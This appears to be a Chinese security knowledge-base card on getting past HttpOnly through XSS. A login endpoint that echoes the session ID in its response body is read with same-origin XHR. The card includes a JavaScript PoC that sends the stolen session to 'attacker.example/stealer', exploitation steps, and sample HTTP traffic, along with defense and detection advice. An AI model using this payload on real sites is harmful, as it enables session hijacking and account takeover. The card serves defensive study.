---
id: web-generic-xss-httponly-session-login-response-body-xhr-steal
title: XSS 窃取 HttpOnly 会话：登录接口用已有会话 Cookie 空 body 重放即在响应体回显 session（Set-Cookie 仍为 httpOnly），同源 XHR 读响应体拿会话值外带
type: scenario
domain: web
path: web/generic/xss
technique: xss-httponly-login-response-body-session-steal
tags:
- xss
- httponly
- cookie
- session-hijack
- xhr
- withcredentials
- response-body
- same-origin
- web
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1465
  verified_at: '2026-12-21T09:17:32+08:00'
  notes: 已对照译文全文与唯一截图核对：登录接口成功响应同时 Set-Cookie(httpOnly) 与 JSON 响应体回显 session；带已有会话 Cookie 的空 body POST 登录接口同样回显；XHR open('POST','/account/login',true)+withCredentials+send(null) 读 xhr.response 外带，与原文一致；截图为攻击者站点弹窗回显 session 值（卡片已用占位域名匿名化）；原文无受影响版本，affected_versions 留空恰当；dedup 复核 top related 为 phpinfo/Apache 400 回显请求头的 HttpOnly 绕过卡，通道与触发接口不同，--force 新增理由成立；译文作者名与真实域名未入卡
url: /docs/web/generic/xss/web-generic-xss-httponly-session-login-response-body-xhr-steal/
draft: false
kb_aliases:
- XSS 窃取 HttpOnly Cookie
- 登录响应体回显 session
- XHR 读响应体绕过 HttpOnly
- HttpOnly 绕过 响应体
- 空 body 重放登录接口取 session
---

## 一句话结论

HttpOnly 只禁止 JS 读 `document.cookie`，Cookie 仍随同源请求自动发送；当站点的登录接口用「已带会话 Cookie + 空 POST body」调用时会在响应体里返回会话 ID（如 JSON `{"session":"…"}`，同时 `Set-Cookie` 里带 `httpOnly`），XSS 即可在同源上下文用 XMLHttpRequest 向登录接口发 POST（浏览器自动携带 HttpOnly Cookie）、读取响应体拿到会话值并外带，完成会话劫持。

## 原理

- **HttpOnly 的作用边界**：它只阻止页面 JS 通过 `document.cookie` 读到该 Cookie；浏览器在匹配请求中仍会自动携带它，包括页面内 XSS 发起的同源 XHR。只要服务端把会话值写进可被 JS 读取的响应体，HttpOnly 就被绕过。
- **本场景的响应体回显**：登录 `POST /Account/Login` 成功时响应同时包含 `Set-Cookie: session=…; secure; httpOnly; domain=…` 与 JSON 响应体 `{"session":"…"}`。更关键的是，用**已有会话 Cookie** 再次 POST 该登录接口（不带任何账号密码、body 为空 `xhr.send(null)`），服务端仍会在响应体返回同一个 session 值。
- **同源 XHR 可读响应体**：XSS 与登录接口同源，`xhr.open('POST', '/account/login', true)` 后 `xhr.response` 即 JSON 文本；同源请求中 XHR 默认就会自动附带当前 Cookie（原文代码仍设置 `withCredentials = true`）。
- **为什么成立**：认证 Cookie 不能读 ≠ 会话值不可读；应用的登录/刷新会话接口把「会话 ID」当作响应数据返回，等于给 XSS 开了一个同源读取通道。攻击者拿到 session 后手工设置 Cookie 即可冒充受害者会话。

## 触发条件

- 目标存在可执行的 XSS（反射/存储/DOM 均可），且与登录接口同源。
- 登录（或会话刷新）接口在响应体中返回会话 ID（如 `{"session":"…"}`），且用已有有效会话 Cookie、不带账密（空 body）调用也会返回该会话值。
- 响应体对该来源可读（同源不受 CORS 限制）。
- 会话未做浏览器指纹/IP/UA 绑定，或绑定可满足，否则窃得后仍需过绑定。

## 利用步骤

1. 找到 XSS 注入点并确认其执行上下文与登录接口同源。
2. 抓包观察登录请求 `POST /Account/Login`：成功响应 `Set-Cookie: session=…; secure; httpOnly` 且响应体为 `{"session":"…"}`。
3. 验证空 body 重放：带当前会话 Cookie、POST body 为空请求登录接口，响应体仍返回相同的 session 值。
4. 在 XSS 中注入 JS：创建 XMLHttpRequest，`open('POST', '/account/login', true)`，`withCredentials = true`，`send(null)`；`onreadystatechange` 到 `readyState == 4` 时读取 `xhr.response`（会话 JSON）。
5. 把响应外带到攻击者域名（`document.location.replace('//attacker.example/stealer?data='+…)` 或图片信标）。
6. 攻击者用拿到的 session 值设置 Cookie 重放请求，接管受害者会话。

## PoC

```javascript
// XSS 内：同源 XHR 空 body POST 登录接口，读响应体中的 session
var xhr = new XMLHttpRequest();
xhr.onreadystatechange = function() {
  if (xhr.readyState == 4) {
    document.location.replace('//attacker.example/stealer?data=' + encodeURIComponent(xhr.response));
  }
};
xhr.open('POST', '/account/login', true);
xhr.withCredentials = true;   // 同源请求默认已带 Cookie；跨源才依赖此标志与 CORS
xhr.send(null);               // 不带账密，仅凭已有会话 Cookie
```

```http
POST /Account/Login HTTP/1.1
Host: <target>
Cookie: session=<victim-session>
Content-Length: 0

HTTP/1.1 200 OK
Set-Cookie: session=<victim-session>; secure; httpOnly
Content-Type: application/json

{"session":"<victim-session>"}
```

```text
# 原文截图：攻击者站点收到会话值并弹窗回显
attacker.example/BFLogger/?session=<session 值>
对话框：YOur session key is = <session>
```

## 变体与关联

- 关联：[[web-generic-xss-httponly-cookie-leak-phpinfo-apache-400]]——同属「HttpOnly 绕过」的同类思路（服务端把会话值放进响应），但那条卡的通道是同源 phpinfo/调试页或旧 Apache 400 错误页**回显请求头**，本卡是应用自身登录接口**响应体回显会话 ID**，触发接口与利用过程不同。
- 变体：任何同源接口在响应体返回 session/token（登录、会话刷新、switch-user、profile JSON 等）都可作为读取通道；`XMLHttpRequest` 可换 `fetch(url, {method:'POST', credentials:'include'})`。
- 边界：会话绑定 IP/UA/设备指纹、SameSite 严格、短有效期与二次验证会降低窃取价值；跨源时受 CORS 限制，同源才成立。

## 检测与防御

- 防御：登录/会话接口不要在响应体返回会话 ID 或密钥（只通过 `Set-Cookie` 下发 httpOnly Cookie）；空 body 或未携带有效凭据的登录请求不得返回会话。
- 防御：修复 XSS；部署 CSP；敏感 Cookie 加 `__Host-`/`SameSite` 前缀；会话绑定设备指纹与短周期。
- 检测：前端页面出现向 login 端点发起的 XHR/fetch 且读取 `response` 后外连；访问日志中登录接口被带 Cookie 的空 body POST 紧随 XSS 页面访问；外连请求 query 中出现 session 形态的值。
